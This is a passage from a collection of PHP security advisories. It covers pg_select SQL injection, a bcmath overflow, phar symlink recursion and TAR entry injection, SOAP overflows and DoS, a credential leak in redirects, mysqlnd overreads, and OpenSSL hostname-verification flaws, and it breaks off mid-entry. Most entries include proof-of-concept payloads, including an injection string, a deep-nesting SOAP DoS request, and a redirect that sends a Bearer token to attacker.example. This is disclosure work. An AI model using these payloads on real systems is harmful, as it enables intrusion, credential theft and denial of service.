With `standard_conforming_strings = on` (the default since PostgreSQL 9.1), `PQescapeStringConn()` does not correctly escape values for the escape string constant `E'...'`, as it does not escape `\` under this configuration. When `PQescapeStringConn()` escapes `'` as `''`, an attacker can trivially terminate the string by escaping the first single quote.

```php
$result = pg_select($db, 'user', ['name' => "zzz\\' OR 1=1 --"]);
// SELECT * FROM "user" WHERE "name"='zzz\'' OR 1=1 --';
var_dump($result); // returned all rows
```

Note that the doubled `\\` is a PHP escape sequence and that the `\` appears only once in the parameter. Also note that `pg_select()` escapes the `'` by doubling it but does not escape the `\`. Consequently, the first of the two `'` characters is escaped (meaning that it represents a literal `'`), while the second terminates the string. Everything after that is interpreted as part of the query.

The solution changes `php_pgsql_convert()` to wrap parameters in non-escaping string constants instead.

## GHSA-x692-q9x7-8c3f — Out-of-bounds write in bccomp() via crafted operand and scale
- CVE: CVE-2026-17544 | Severity: high | CVSS: None `None` | CWE: CWE-121, CWE-787
- Published: 2026-07-30T11:03:07Z | URL: https://github.com/php/php-src/security/advisories/GHSA-x692-q9x7-8c3f
- Affected php/ext-bcmath: vulnerable <8.4.24 patched 8.4.24
- Affected php/ext-bcmath: vulnerable <8.5.9 patched 8.5.9
- Credits: recepasan, iluuu1994

A call to `bccomp()` with attacker-supplied inputs can lead to an out-of-bounds write to either stack or heap memory. The bug occurs in `bc_str2num()` when the scale truncates a number whose trailing zeros are subsequently trimmed.

https://github.com/php/php-src/blob/a480965c90b4f4948f211c8b139788371e031838/ext/bcmath/libbcmath/src/str2num.c#L169-L185

`str_scale` later determines the number of digits after the decimal point in the resulting string.

https://github.com/php/php-src/blob/a480965c90b4f4948f211c8b139788371e031838/ext/bcmath/libbcmath/src/str2num.c#L203

The string is later populated using `bc_copy_and_toggle_bcd(nptr, fractional_ptr, fractional_end)`.

https://github.com/php/php-src/blob/a480965c90b4f4948f211c8b139788371e031838/ext/bcmath/libbcmath/src/str2num.c#L213

Note that we have shortened the allocated string (`str_scale -= fractional_end - fractional_new_end;`) but have not adjusted `fractional_end` itself. Consequently, `bc_copy_and_toggle_bcd(nptr, fractional_ptr, fractional_end)` will copy the original, untruncated string into a buffer that is too small, leading to an out-of-bounds write.

BCMath uses a small stack-allocated arena for numbers before falling back to heap allocation, enabling both stack and heap corruption, depending on where the buffer is allocated.

The patch adds `fractional_end = fractional_new_end;` after the zero truncation.


## GHSA-vc5h-9ppw-p5f3 — Stack overflow in phar with circular symlinks
- CVE: CVE-2026-7260 | Severity: medium | CVSS: 5.5 `CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:N/I:N/A:H` | CWE: CWE-400, CWE-674
- Published: 2026-07-30T11:03:15Z | URL: https://github.com/php/php-src/security/advisories/GHSA-vc5h-9ppw-p5f3
- Affected php/ext-phar: vulnerable <8.2.33 patched 8.2.33
- Affected php/ext-phar: vulnerable <8.3.33 patched 8.3.33
- Affected php/ext-phar: vulnerable <8.4.24 patched 8.4.24
- Affected php/ext-phar: vulnerable <8.5.9 patched 8.5.9
- Credits: calvinytt, 34selen, TristanInSec

`phar_get_link_source()` in `ext/phar/util.c` recursively follows symbolic links in phar archives without any depth limit or cycle detection. A crafted tar-based phar archive containing circular symlinks causes unbounded recursion, exhausting the C stack and crashing the PHP process.

https://github.com/php/php-src/blob/cbc0489126a7682796aad1e5fb4e51de74af162c/ext/phar/util.c#L60-L82

```bash
python3 -c "
import tarfile
with tarfile.open('circular_symlinks.tar', 'w') as tar:
    a = tarfile.TarInfo(name='file_a'); a.type = tarfile.SYMTYPE; a.linkname = 'file_b'; tar.addfile(a)
    b = tarfile.TarInfo(name='file_b'); b.type = tarfile.SYMTYPE; b.linkname = 'file_a'; tar.addfile(b)
"

php -r '
$p = new PharData("circular_symlinks.tar");
$p["file_a"]->getContent();
'
# Expected: Segmentation fault (stack overflow)
```

## GHSA-9f67-6fw4-hpfp — PHP on Windows: Reserved Device Names Are Not Rejected Before File/Stream I/O which can cause DoS
- CVE: CVE-2026-17545 | Severity: medium | CVSS: None `None` | CWE: CWE-67
- Published: 2026-09-24T10:06:19Z | URL: https://github.com/php/php-src/security/advisories/GHSA-9f67-6fw4-hpfp
- Affected other/php-src: vulnerable <8.2.34 patched 8.2.34
- Affected other/php-src: vulnerable <8.3.35 patched 8.3.35
- Affected other/php-src: vulnerable <8.4.26 patched 8.4.26
- Affected other/php-src: vulnerable <8.5.11 patched 8.5.11
- Credits: crisprss, OSTIF-Derek

### Summary

On Windows, PHP's filesystem and stream APIs do not reject reserved device names such as `CON`, `PRN`, `AUX`, `NUL`, `COM1` to `COM9`, `LPT1` to `LPT9`, `CONIN$` and `CONOUT$` when they appear as a component of a path. An attacker-controlled filename therefore reaches `CreateFileW()` and opens a device instead of the regular file the application expected, which can block or hang the request and exhaust worker processes.

### Details

Paths from application code flow through the stream wrapper layer into the Windows I/O layer. `file_get_contents()` opens the requested path via `php_stream_open_wrapper_ex()`, and `move_uploaded_file()` reaches `VCWD_RENAME()` and `php_copy_file_ex()`, so paths built from user-controlled upload filenames arrive at the same place.

The Windows path validation macro checks only for trailing spaces and certain trailing dots:

https://github.com/php/php-src/blob/php-8.5.10/win32/ioutil.h#L156-L169

There is no check for reserved device names, and `php_win32_ioutil_open_w()` passes the path straight to `CreateFileW()`:

https://github.com/php/php-src/blob/php-8.5.10/win32/ioutil.c#L205

That device handles can result from ordinary file opening is visible further on, where a handle whose `GetFileType()` is `FILE_TYPE_CHAR` is marked as `S_IFCHR` in `win32/ioutil.c` and simply flagged as non-seekable in `main/streams/plain_wrapper.c`, rather than being rejected.

The fix adds `php_win32_ioutil_path_kind_w()` and `php_win32_ioutil_path_kind_a()`, which classify a path as ordinary, a bare device name, or a path containing a reserved component. Reserved components are rejected with `ERROR_INVALID_NAME` before any I/O, while bare device names such as `NUL` and `NUL:` keep working for backwards compatibility, and DOS device paths (`\\.\`, `\\?\` and `\??\`) are left alone because Windows does not map device names inside them. Variants such as `NUL.txt`, `aux:stream` and `NUL ` are resolved through `RtlIsDosDeviceName_U` so that PHP follows the behaviour of the Windows version it runs on.

### PoC

```php
<?php
$base = 'C:\\temp\\php-poc';
$file = $_GET['file'] ?? 'test.txt';
$path = $base . DIRECTORY_SEPARATOR . $file;

echo "path = " . $path . PHP_EOL;
echo file_get_contents($path);
```

Requesting the script with `?file=CON`, `?file=CONIN$` or `?file=NUL.txt` makes PHP open the corresponding device rather than failing on a missing file. `CONIN$` blocks waiting for console input, which holds the request open.

The regression test is `ext/standard/tests/file/ghsa-9f67-6fw4-hpfp-win32.phpt`.

### Impact

A PHP application on Windows that builds a path from user input, such as a download endpoint or an upload destination taken from the client-supplied filename, can be made to operate on a device instead of a file. Depending on the device and the operation this blocks or hangs the request, produces unexpected read and write behaviour, or returns errors from the native API. Under concurrency, repeated requests to a blocking device exhaust the worker pool and deny service.

Only Windows deployments are affected. Reserved names are a Windows filesystem concept, and paths like `CON.txt` are devices there rather than ordinary filenames, which is why application-level path joining and normalisation does not catch them. The same class of issue has required fixes in other language ecosystems.


## GHSA-j3wh-g957-2m85 — Phar TAR phar_tar_number() Integer Overflow - Archive Entry Injection
- CVE: CVE-2026-6103 | Severity: medium | CVSS: 4.0 `CVSS:3.1/AV:L/AC:L/PR:N/UI:N/S:U/C:N/I:L/A:N` | CWE: 
- Published: 2026-09-24T10:06:27Z | URL: https://github.com/php/php-src/security/advisories/GHSA-j3wh-g957-2m85
- Affected php/ext-phar: vulnerable <8.2.34 patched 8.2.34
- Affected php/ext-phar: vulnerable <8.3.35 patched 8.3.35
- Affected php/ext-phar: vulnerable <8.4.26 patched 8.4.26
- Affected php/ext-phar: vulnerable <8.5.11 patched 8.5.11
- Credits: arnoldasr, Oblivionsage, OSTIF-Derek

### Summary

`phar_tar_number()` parses the octal size field of a TAR header into a `uint32_t` with no overflow check. The field is 11 octal digits wide and holds values up to `0x1FFFFFFFF`, so a size above `0xFFFFFFFF` silently wraps. The parser then skips the wrong number of data blocks and interprets attacker-controlled file content as the next TAR header, which lets a crafted archive inject entries that `PharData` reports and extracts as if they were genuine.

### Details

The parser accumulates octal digits without bounding the result:

https://github.com/php/php-src/blob/php-8.5.10/ext/phar/tar.c#L23-L38

| Octal field | True value | `uint32_t` result | Effect |
|---|---|---|---|
| `37777777777` | 0xFFFFFFFF | 4294967295 | largest value that does not wrap |
| `40000000000` | 0x100000000 | 0 | size wraps to 0 |
| `40000000001` | 0x100000001 | 1 | size wraps to 1 |
| `40000001000` | 0x100000200 | 512 | size wraps to 512 |

When the size wraps to 0 the parser reads the size at line 275, rounds it up to a block boundary at line 585 where `(0 + 511) & ~511` stays 0, then skips the data because the `size > 0` condition at line 587 is false. The next 512 bytes read are the entry's own data, parsed as a TAR header.

The GNU long filename path has an overflow check, but it only rejects `UINT_MAX` and `0`:

https://github.com/php/php-src/blob/php-8.5.10/ext/phar/tar.c#L368

A size that wraps to 1 passes it and allocates a one-byte buffer for what the header declares as a filename of more than 4 GB.

GNU `tar` rejects the same archive with `not stopped at a record boundary`, while `PharData` accepts it and exposes the injected entries.

The fix replaces the size parse with `phar_tar_size()`, which accumulates into a `uint64_t`, rejects the GNU base-256 encoding, requires the whole field to be consumed, and refuses any value above `UINT32_MAX - 511`. It also introduces `phar_tar_type_has_data()` so the data blocks of every entry type that carries data are skipped, and rejects the unsupported GNU long link record outright.

### PoC

1. Build a TAR archive with a legitimate entry followed by an entry whose size field is `40000000000`.
2. Place a valid TAR header in the data block immediately after that entry.
3. Open the archive with `new PharData($file)`.

The injected header is parsed as a real entry with an attacker-chosen name, size and content, and appears in the manifest alongside the legitimate entries. Reading through `phar://` and extracting with `extractTo()` both return the injected version. Giving the injected entry the same name as a legitimate one replaces the original in the manifest, and a single overflow entry can introduce any number of further entries.

The regression tests `ext/phar/tests/tar/GHSA-j3wh-g957-2m85-size.phpt`, `-longlink.phpt` and `-typeflag.phpt` cover the wrapped size, the long filename check and the entry types that carry data.

### Impact

An application that opens an untrusted TAR archive with `PharData` or the `phar://` stream wrapper sees a set of entries that differs from what the archive actually contains, and `extractTo()` writes the injected entries to disk. Tooling that validates an archive before extracting it can be made to inspect one set of files and extract another.

Composer's `TarDownloader` uses `new PharData($file)` followed by `extractTo()` for every `.tar.gz` package, so a crafted package can place files into `vendor/` that are not present in the archive as any other tool reads it.


## GHSA-cj93-vc83-wgqv — Integer overflow to buffer overflow in soap HTTP parsing
- CVE: CVE-2025-14181 | Severity: medium | CVSS: 6.5 `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:N/I:L/A:H` | CWE: 
- Published: 2026-09-24T10:06:31Z | URL: https://github.com/php/php-src/security/advisories/GHSA-cj93-vc83-wgqv
- Affected php/ext-soap: vulnerable <8.2.34 patched 8.2.34
- Affected php/ext-soap: vulnerable <8.3.35 patched 8.3.35
- Affected php/ext-soap: vulnerable <8.4.26 patched 8.4.26
- Affected php/ext-soap: vulnerable <8.5.11 patched 8.5.11
- Credits: ndossche

### Summary

The SOAP HTTP client guards its response buffer growth with a check that relies on signed integer overflow, which is undefined behaviour and is not guaranteed to trigger. When the check is optimised away, a malicious SOAP server can make the client allocate a buffer far smaller than the data it then writes into it, producing a heap buffer overflow.

### Details

`get_http_body()` in `ext/soap/php_http.c` accumulates chunked response data and checks for overflow like this:

https://github.com/php/php-src/blob/php-8.5.10/ext/soap/php_http.c#L1494-L1499

`http_buf_size` and `buf_size` are both `int`, so `http_buf_size + buf_size + 1 < 0` can only become true through signed integer overflow. That is undefined behaviour, and a compiler is free to assume it never happens and remove the branch. This was tested with Clang 20.1.7 and GCC 15.1.1, where the check did not trigger; other compilers and versions may behave differently, so the check cannot be relied upon.

Once the check is gone, `zend_string_realloc()` is reached with a length such as `18446744073709551614`. Adding the `zend_string` header overflows again, far too few bytes are allocated, and the following read loop writes past the end of the allocation.

The fix switches the accumulated size to `size_t`, bounds each growth step against `ZSTR_MAX_LEN` before allocating, and uses `zend_string_safe_realloc()` so the multiplication and addition are checked.

### PoC

A SOAP server that responds with `Transfer-Encoding: chunked` and declares a chunk size of `0x7fffffff`, followed by a second chunk header of the same size, drives the buffer size past `INT_MAX` on the reallocation for the second chunk. The regression test `ext/soap/tests/bugs/GHSA-cj93-vc83-wgqv.phpt` reproduces this against a local server. It needs several gigabytes of free memory, since the overflow is only reached after a genuinely large buffer has been built.

### Impact

A malicious SOAP server, or a man-in-the-middle on a plaintext SOAP connection, can overflow a heap buffer in a `SoapClient` that talks to it. The consequences depend on the heap layout and the compiler used to build PHP, ranging from a crash to memory corruption.

The bug only manifests on builds where the compiler discards the undefined signed-overflow check, and it requires the client to accept a multi-gigabyte response. Setting a low `memory_limit` causes an out-of-memory error before the overflow is reached and serves as a workaround.


## GHSA-rgrp-mwpx-f6rm — SOAP: Unbounded Recursion in Server-Side cleanup_xml_node
- CVE: CVE-2026-91765 | Severity: high | CVSS: 7.5 `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` | CWE: 
- Published: 2026-09-24T10:06:35Z | URL: https://github.com/php/php-src/security/advisories/GHSA-rgrp-mwpx-f6rm
- Affected php/ext-soap: vulnerable <8.2.34 patched 8.2.34
- Affected php/ext-soap: vulnerable <8.3.35 patched 8.3.35
- Affected php/ext-soap: vulnerable <8.4.26 patched 8.4.26
- Affected php/ext-soap: vulnerable <8.5.11 patched 8.5.11
- Credits: ExPatch-LLC, alexandre-daubois

### Summary

`cleanup_xml_node()` in the SOAP XML parser recurses once per XML nesting level with no depth limit. An unauthenticated attacker can post a SOAP request containing tens of thousands of nested elements to any `SoapServer` endpoint, exhaust the stack and crash the process. The same unbounded recursion exists in the SOAP value decoder and in the WSDL node search helper.

### Details

`cleanup_xml_node()` walks the parsed document to remove blank text and comment nodes and descends into every child without a depth counter:

https://github.com/php/php-src/blob/php-8.5.10/ext/soap/php_xml.c#L39-L67

It runs after libxml2 has finished parsing, on the path taken by `SoapServer::handle()`:

```
SoapServer::handle()
  -> soap_xmlParseFile("php://input")
    -> xmlCreateFileParserCtxt()
    -> xmlParseDocument()
    -> cleanup_xml_node(ctxt->myDoc->children)
```

libxml2 applies its own limits while parsing, but this traversal is PHP's own post-parse step and had none. `soap_xmlParseMemory()` has the call commented out, so the reachable path is the `php://input` one used by the server.

Two further functions recurse on the same attacker-controlled structure: `master_to_zval_int()` in `ext/soap/php_encoding.c`, which follows `href` references and could also be driven into a cycle, and `get_node_with_attribute_recursive_ex()` in `ext/soap/php_xml.c`, which searches WSDL documents.

The fix introduces `SOAP_MAX_XML_DEPTH` (2048) and `SOAP_MAX_DECODE_DEPTH`, rewrites `cleanup_xml_node()` and the WSDL search as iterative traversals, and tracks a decode depth in the SOAP globals so `href` chains and cycles are rejected rather than followed indefinitely. Documents nested deeper than the limit are refused before traversal.

### PoC

```php
<?php
$depth = 50000;
$body = '<?xml version="1.0"?><SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/"><SOAP-ENV:Body>'
      . str_repeat('<a>', $depth) . str_repeat('</a>', $depth)
      . '</SOAP-ENV:Body></SOAP-ENV:Envelope>';

$ctx = stream_context_create(['http' => [
    'method' => 'POST',
    'header' => "Content-Type: text/xml\r\n",
    'content' => $body,
]]);
file_get_contents('http://target/soap-endpoint.php', false, $ctx);
```

The target crashes with SIGSEGV inside `cleanup_xml_node()`. The payload is small on the wire, since 50,000 nested tags compress to a few kilobytes. No WSDL interaction, authentication or special configuration is required.

The regression tests `ext/soap/tests/GHSA-rgrp-mwpx-f6rm.phpt`, `GHSA-rgrp-mwpx-f6rm-href-chain.phpt` and `GHSA-rgrp-mwpx-f6rm-href-cycle.phpt` cover the deep document, the `href` chain and the `href` cycle.

### Impact

Any PHP application exposing a `SoapServer` endpoint can be crashed by a single unauthenticated HTTP request. Under PHP-FPM the worker handling the request dies, and a stream of such requests exhausts the worker pool and takes the endpoint offline. This is a denial of service; the stack exhaustion does not give control over the crash.


## GHSA-fpwc-w8rq-cr92 — Cross-origin credential leak in HTTP stream wrapper redirects
- CVE: CVE-2026-91766 | Severity: medium | CVSS: 5.9 `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N` | CWE: CWE-200, CWE-522
- Published: 2026-09-24T10:06:39Z | URL: https://github.com/php/php-src/security/advisories/GHSA-fpwc-w8rq-cr92
- Affected php/ext-standard: vulnerable <8.2.34 patched 8.2.34
- Affected php/ext-standard: vulnerable <8.3.35 patched 8.3.35
- Affected php/ext-standard: vulnerable <8.4.26 patched 8.4.26
- Affected php/ext-standard: vulnerable <8.5.11 patched 8.5.11
- Credits: q2a3z, iliaal, alexandre-daubois

### Summary

When the `http://` stream wrapper follows a redirect it forwards the user-supplied `Authorization`, `Cookie` and `Proxy-Authorization` headers unchanged, even when the redirect target is a different host, a different port, or a downgrade from HTTPS to HTTP. A server that can steer a redirect therefore receives credentials that were only meant for the original origin. This is the same class of issue that libcurl fixed in 7.58.0 (CVE-2018-1000007).

### Details

Headers supplied through `stream_context_create()` are carried into the redirected request together with the rest of the context. Before the redirect is issued, the wrapper strips only `Content-Length` and `Content-Type`, and only when the method changes:

https://github.com/php/php-src/blob/php-8.5.10/ext/standard/http_fopen_wrapper.c#L703-L704

The flags handed to the recursive call carry no notion of the origin the credentials belong to:

https://github.com/php/php-src/blob/php-8.5.10/ext/standard/http_fopen_wrapper.c#L1133

The fix records the effective origin of the current request, being scheme, host and port with the default port filled in, and compares it with the parsed redirect target. When they differ, a new `HTTP_WRAPPER_STRIP_AUTH` flag is set and the three credential headers are removed from the user header bag before the next request is built. The flag is sticky, so credentials stay withheld for any further hops after a cross-origin one, matching libcurl's behaviour with `CURLOPT_UNRESTRICTED_AUTH` disabled.

Removing the last header from the bag also required `strip_header()` to drop the line break preceding it. Without that, the CRLF appended after the bag ends the header block early and the body of a body-preserving 307 or 308 redirect is corrupted. The same rewrite makes `strip_header()` scan line by line, so a repeated header, a folded continuation line, or the header name appearing inside another header's value can no longer leave the real header in place.

### PoC

A request to `https://example.com/api` carrying `Authorization: Bearer <token>` that is answered with `302 Found` to `https://attacker.example/` results in the attacker's server receiving the `Authorization` header:

```php
<?php
$ctx = stream_context_create(['http' => [
    'header' => "Authorization: Bearer SECRET\r\nCookie: sid=abc",
    'follow_location' => 1,
]]);
file_get_contents('https://example.com/api', false, $ctx);
```

The regression test `ext/standard/tests/http/ghsa-fpwc-w8rq-cr92.phpt` runs two local servers on different ports and asserts that credentials are dropped on the cross-origin hop and on every hop after it, while being preserved when every hop stays on the same origin.

### Impact

Any application that uses `file_get_contents()`, `fopen()` or another `http://` stream with credential headers and leaves `follow_location` at its default is affected. An attacker who controls a redirect target, or a legitimate service that redirects to a third party, receives the bearer token, session cookie or proxy credentials of the caller. A redirect from HTTPS to HTTP additionally exposes them in cleartext on the network.


## GHSA-r6x9-5r99-36j7 — Various packet overreads in mysqlnd_writeprotocol.c
- CVE: CVE-2025-1218 | Severity: low | CVSS: 3.1 `CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N` | CWE: 
- Published: 2026-09-24T10:06:44Z | URL: https://github.com/php/php-src/security/advisories/GHSA-r6x9-5r99-36j7
- Affected php/ext-mysqlnd: vulnerable <8.2.34 patched 8.2.34
- Affected php/ext-mysqlnd: vulnerable <8.3.35 patched 8.3.35
- Affected php/ext-mysqlnd: vulnerable <8.4.26 patched 8.4.26
- Affected php/ext-mysqlnd: vulnerable <8.5.11 patched 8.5.11
- Credits: bao00065, cxxz16, TristanInSec, HO-9, OSTIF-Derek, ndossche

### Summary

The mysqlnd wire protocol parser reads fields out of server packets before checking that the packet still holds enough bytes for them. A malicious or compromised MySQL server can send a truncated packet and make the client read past the end of the packet buffer, which is undefined behaviour and can crash the process.

### Details

`BAIL_IF_NO_MORE_DATA` only guarantees that a single byte remains, but several call sites then read two or more bytes before re-checking. For example, the 2-byte read here happens before the over-read is detected:

https://github.com/php/php-src/blob/8b682743196e765debb5056e56a97a67304f5e62/ext/mysqlnd/mysqlnd_wireprotocol.c#L871-L877

The same pattern occurs in the greeting, OK, EOF, auth-switch, cached-sha2, change-user, result-set header, prepared-statement response and row packet handlers. In addition, `php_mysqlnd_net_field_length()` and `php_mysqlnd_net_field_length_ll()` decode a length-encoded integer whose first byte selects a 3, 4 or 9 byte form, and read that many bytes without confirming they are present, so they can read 1 to 9 bytes out of bounds.

The fix replaces the single-byte guard with `BAIL_IF_NOT_ENOUGH_DATA_EX(n)`, which checks the exact number of bytes each read needs, and gives both field-length helpers a `remaining_size` argument so they return `MYSQLND_INVALID_NET_FIELD_LENGTH` instead of reading beyond the packet.

### PoC

The regression tests added with the fix drive a fake MySQL server that emits truncated packets for each affected handler, for example `ext/mysqli/tests/ghsa-r6x9-5r99-36j7-greet-packet.phpt` and `ext/mysqli/tests/ghsa-r6x9-5r99-36j7-ok-packet-affected-rows.phpt`. Running them against an unpatched build under AddressSanitizer reports the out-of-bounds reads.

### Impact

Applications connecting to an untrusted or compromised MySQL server can be crashed, giving a denial of service. The bytes read past the buffer influence parsed field values but are not returned to the server, and the reads stay within the process heap. Applications that only connect to trusted database servers are not exposed.


## GHSA-xr7j-rvgx-xq5p — Heap-buffer-overflow in php_openssl_matches_wildcard_name on crafted server cert wildcard CN
- CVE: CVE-2026-91767 | Severity: medium | CVSS: 6.5 `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` | CWE: CWE-122
- Published: 2026-09-24T10:06:47Z | URL: https://github.com/php/php-src/security/advisories/GHSA-xr7j-rvgx-xq5p
- Affected php/ext-openssl: vulnerable <8.2.34 patched 8.2.34
- Affected php/ext-openssl: vulnerable <8.3.35 patched 8.3.35
- Affected php/ext-openssl: vulnerable <8.4.26 patched 8.4.26
- Affected php/ext-openssl: vulnerable <8.5.11 patched 8.5.11
- Credits: flex0geek

### Summary

`php_openssl_matches_wildcard_name()` in `ext/openssl/xp_ssl.c` underflows the length argument passed to `memchr()` when a TLS server certificate presents a wildcard name whose literal characters are together longer than the hostname being verified. A malicious server presenting such a certificate makes the PHP client read up to `SIZE_MAX` bytes past the end of a heap allocation. The path is reachable from any default client stream, because `verify_peer_name` is enabled by default.

### Details

The guard before the `memchr()` call only accounts for the suffix length:

https://github.com/php/php-src/blob/php-8.5.10/ext/openssl/xp_ssl.c#L435-L441

The third argument is `subject_len - suffix_len - prefix_len`. `subject_len` and `suffix_len` are `size_t` while `prefix_len` is `ptrdiff_t`, so the usual arithmetic conversions promote the whole expression to `size_t`. With a certificate name of `aaa*aa` verified against `aaaa`, the prefix is 3 and the suffix is 2 against a 4-byte subject, so the length computes as `(size_t)(4 - 2 - 3)` and wraps to `SIZE_MAX`. `memchr()` then scans from `subjectname + prefix_len` until it finds a `.` or hits unmapped memory.

The fix makes `prefix_len` a `size_t` and changes the guard to `suffix_len + prefix_len <= subject_len`, so the subtraction can no longer wrap.

### PoC

Create a CA and a server certificate whose CN is a wildcard pattern longer than the hostname:

```sh
mkdir -p /tmp/tls-poc && cd /tmp/tls-poc
openssl req -x509 -newkey rsa:2048 -keyout ca.key -out ca.crt -days 30 -nodes -subj "/CN=poc-ca"
openssl req -newkey rsa:2048 -keyout server.key -out server.csr -nodes -subj "/CN=aaa*aa"
openssl x509 -req -in server.csr -CA ca.crt -CAkey ca.key -CAcreateserial -out server.crt -days 30
```

Serve it from a local TLS listener, then run the client with a shorter `peer_name`:

```php
<?php
$ctx = stream_context_create([
    'ssl' => [
        'verify_peer'      => true,
        'verify_peer_name' => true,
        'cafile'           => '/tmp/tls-poc/ca.crt',
        'peer_name'        => 'aaaa',
    ],
    'http' => ['method' => 'GET', 'timeout' => 5],
]);
$body = @file_get_contents('https://127.0.0.1:18443/', false, $ctx);
var_dump(error_get_last());
```

```sh
USE_ZEND_ALLOC=0 ASAN_OPTIONS=detect_leaks=0:halt_on_error=0 ./sapi/cli/php repro.php
```

```
==3801043==ERROR: AddressSanitizer: heap-buffer-overflow
READ of size 6559 at 0x50300003eac0 thread T0
0x50300003eac0 is located 0 bytes after 32-byte region [0x50300003eaa0,0x50300003eac0)
    #1 php_openssl_matches_wildcard_name ext/openssl/xp_ssl.c:438
    #2 php_openssl_matches_common_name ext/openssl/xp_ssl.c:542
    #3 php_openssl_apply_peer_verification_policy ext/openssl/xp_ssl.c:635
    #4 php_openssl_enable_crypto ext/openssl/xp_ssl.c:1894
```

`USE_ZEND_ALLOC=0` is needed so that AddressSanitizer sees the boundary of the heap-allocated peer name; with the Zend allocator the read still happens but stays inside a pre-allocated chunk. In a production build without a sanitizer the scan continues through the libc heap until it finds a `.` or reaches an unmapped page and the process crashes.

### Impact

A server that a PHP client connects to over TLS can cause an out-of-bounds read of unbounded length during hostname verification, crashing the process and producing a denial of service. The scan stops at the first `.` byte it encounters and its result only feeds the accept or reject decision, so no heap content is returned to the attacker.

It applies to any client stream using the default `verify_peer_name`, including `file_get_contents()`, `fopen()` and `stream_socket_client()` on `https://` and `tls://`. The attacker must be able to present the crafted certificate, either by controlling the server or by being trusted through the CA in use.


## GHSA-vvx9-73fr-5jjx — TLS Hostname Verification Falls Back to CN After SAN Mismatch
- CVE: CVE-2026-91769 | Severity: medium | CVSS: 4.3 `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N` | CWE: 
- Published: 2026-09-24T10:06:51Z | URL: https://github.com/php/php-src/security/advisories/GHSA-vvx9-73fr-5jjx
- Affected php/ext-openssl: vulnerable <8.2.34 patched 8.2.34
- Affected php/ext-openssl: vulnerable <8.3.35 patched 8.3.35
- Affected php/ext-openssl: vulnerable <8.4.26 patched 8.4.26
- Affected php/ext-openssl: vulnerable <8.5.11 patched 8.5.11
- Credits: christos-cantina-security, DavidKorczynski, benzdeus

### Summary

PHP's OpenSSL stream peer verification checks the certificate's subjectAltName entries first and, whenever no entry matches, falls back to the Common Name. RFC 6125 requires the CN to be ignored once the certificate presents any service identity, so a certificate carrying a non-matching DNS SAN was still accepted when its CN matched the requested `peer_name`. A certificate trusted by the client for one name can therefore be used to impersonate another.

### Details

`php_openssl_apply_peer_verification_policy()` tries the SAN list and then unconditionally falls back to the CN:

https://github.com/php/php-src/blob/php-8.5.10/ext/openssl/xp_ssl.c#L635-L641

In the tested build a certificate with `CN=victim.test` and `SAN=DNS:attacker.test` was accepted for `peer_name=victim.test`. A control certificate with `CN=other.test` and the same SAN was rejected, confirming that acceptance came from the CN and that a SAN mismatch did not suppress the fallback.

The fix makes `php_openssl_matches_san_list()` report whether the certificate presented a service identity, meaning a DNS SAN, a URI SAN, or an SRV-ID `otherName` (OID 1.3.6.1.5.5.7.8.7). When one is present and none matched, verification now fails with `Peer certificate subjectAltName did not match expected name` instead of consulting the CN. Certificates with no service identity at all keep the CN fallback for backwards compatibility.

### PoC

Certificate for the accepted case:

```ini
[req]
distinguished_name = dn
prompt = no
x509_extensions = v3_req

[dn]
CN = victim.test

[v3_req]
subjectAltName = @alt_names
extendedKeyUsage = serverAuth

[alt_names]
DNS.1 = attacker.test
```

The rejected control uses the same file with `CN = other.test`.

```php
<?php
$ctx = stream_context_create([
    'ssl' => [
        'verify_peer' => true,
        'verify_peer_name' => true,
        'allow_self_signed' => false,
        'cafile' => $argv[2],
        'peer_name' => $argv[3] ?? 'victim.test',
    ],
    'http' => ['ignore_errors' => true, 'timeout' => 5],
]);

$data = @file_get_contents($argv[1], false, $ctx);
echo $data === false ? "FAIL\n" : "OK\n";
```

Steps:

1. Create a local CA certificate.
2. Issue one server certificate with `CN=victim.test` and `SAN=DNS:attacker.test`.
3. Issue a control certificate with `CN=other.test` and the same SAN.
4. Serve each certificate in turn from a local TLS server.
5. Run the client with `peer_name=victim.test` and the CA certificate.

The first certificate prints `OK` (accepted) and the control prints `FAIL`.

### Impact

A certificate that a client trusts for one hostname can be used to impersonate a different hostname, as long as the attacker's certificate carries the target name in its Common Name. This matters where certificates come from a private PKI, an internal CA, or any environment where an attacker can obtain a certificate whose CN it does not control the SAN for. It affects every client stream that relies on the default `verify_peer_name`, including `file_get_contents()`, `fopen()` and `stream_socket_client()` over `https://` and `tls://`.


## GHSA-62xp-839h-2637 — IPv6 ACL bypass in FastCGI listen.allowed_clients due to partial address comparison (memcmp 12 bytes)
- CVE: CVE-2026-91768 | Severity: medium | CVSS: 6.5 `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` | CWE: 
- Published: 2026-09-24T10:06:55Z | URL: https://github.com/php/php-src/security/advisories/GHSA-62xp-839h-2637
- Affected php/PHP-FPM: vulnerable <8.2.34 patched 8.2.34
- Affected php/PHP-FPM: vulnerable <8.3.35 patched 8.3.35
- Affected php/PHP-FPM: vulnerable <8.4.26 patched 8.4.26
- Affected php/PHP-FPM: vulnerable <8.5.11 patched 8.5.11
- Credits: iluuu1994, alexandre-daubois, l8BL, OSTIF-Derek, iliaal

### Summary

The IPv6 branch of the FastCGI client access check compares only the first 12 bytes of a 16-byte IPv6 address, so `listen.allowed_clients` matches on a /96 prefix instead of the exact address. An attacker who can source an address sharing the first 96 bits with an allowed one passes the check and reaches the FastCGI endpoint.

### Details

`fcgi_is_allowed()` in `main/fastcgi.c` compares IPv6 client addresses with a hard-coded length of 12:

https://github.com/php/php-src/blob/php-8.5.10/main/fastcgi.c#L1334

An exact IPv6 comparison must cover all 16 bytes of `struct in6_addr`. The IPv4 branch above it compares its full 4 bytes correctly, and the `IN6_IS_ADDR_V4MAPPED` branch legitimately uses a 12-byte offset to reach the embedded IPv4 address, but that offset is not a valid length for a plain IPv6 comparison. Allowed addresses are parsed as full addresses with `inet_pton(AF_INET6, ...)`, so the truncated comparison silently widens every configured entry to a /96 network.

